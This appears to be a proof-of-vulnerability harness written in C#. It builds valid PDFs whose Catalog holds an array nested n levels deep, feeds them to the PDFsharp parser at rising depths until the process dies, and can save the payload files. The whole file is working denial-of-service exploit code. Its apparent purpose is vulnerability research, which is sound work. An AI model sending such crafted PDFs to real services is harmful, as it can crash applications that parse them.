// PoV — PDFsharp, nested PDF array. Uses the shared NuGet harness (ttt/nuget/Ttt.PovRunner):
// generate g(n), consume, one line per level until the consumer dies or the watchdog fires.
//
//   dotnet run                      escalate g(1), g(2), ...
//   dotnet run -- --emit ../input   rewrite the committed payloads
//
// Built from the .NET TTT finding for this loader (results/ttt-analysis.txt): the self-referential
// PdfArray -> PdfItem composite and its triggered parse traversal reachable from PdfReader.Open. A
// valid PDF whose Catalog carries /X with an array nested n deep ([[[...0...]]]) drives the object
// parser once per nesting level. (Same nested-array payload family as the mvn pdfbox / npm pdf-lib /
// pypi pypdf / go pdfcpu instances.)
using System.Text;
using Ttt.PovRunner;
using PdfSharp.Pdf.IO;

// PDFsharp 6.x requires acknowledging a license before use; accept the AGPL (open-source) license.
PdfSharp.PdfSharpLicense.SetAgplLicense();

// A valid PDF-1.4 file with a cross-reference table. The Catalog (object 1) carries /X whose value is
// an array nested n deep around 0; parsing the Catalog descends it.
static byte[] Generate(int level)
{
    var n = Math.Max(1, level);
    var arr = new StringBuilder();
    arr.Append('[', n);
    arr.Append('0');
    arr.Append(']', n);

    var objs = new[]
    {
        "<< /Type /Catalog /Pages 2 0 R /X " + arr + " >>",
        "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 100 100] >>",
    };

    var body = new StringBuilder();
    body.Append("%PDF-1.4\n");
    var offsets = new int[objs.Length + 1];
    for (var i = 0; i < objs.Length; i++)
    {
        offsets[i + 1] = body.Length;
        body.Append(i + 1).Append(" 0 obj\n").Append(objs[i]).Append("\nendobj\n");
    }
    var xrefPos = body.Length;
    body.Append("xref\n0 ").Append(objs.Length + 1).Append('\n');
    body.Append("0000000000 65535 f \n");
    for (var i = 1; i <= objs.Length; i++)
        body.Append(offsets[i].ToString("D10")).Append(" 00000 n \n");
    body.Append("trailer\n<< /Size ").Append(objs.Length + 1).Append(" /Root 1 0 R >>\n");
    body.Append("startxref\n").Append(xrefPos).Append("\n%%EOF");
    return Encoding.ASCII.GetBytes(body.ToString());
}

static void Consume(byte[] data)
{
    // Open parses the document; parsing the Catalog descends the nested /X array.
    using var ms = new MemoryStream(data);
    using var doc = PdfReader.Open(ms, PdfDocumentOpenMode.Import);
    _ = doc.PageCount;
}

return BoundedRunner.Run(args, Generate, Consume, "nested-array-{0}.pdf");
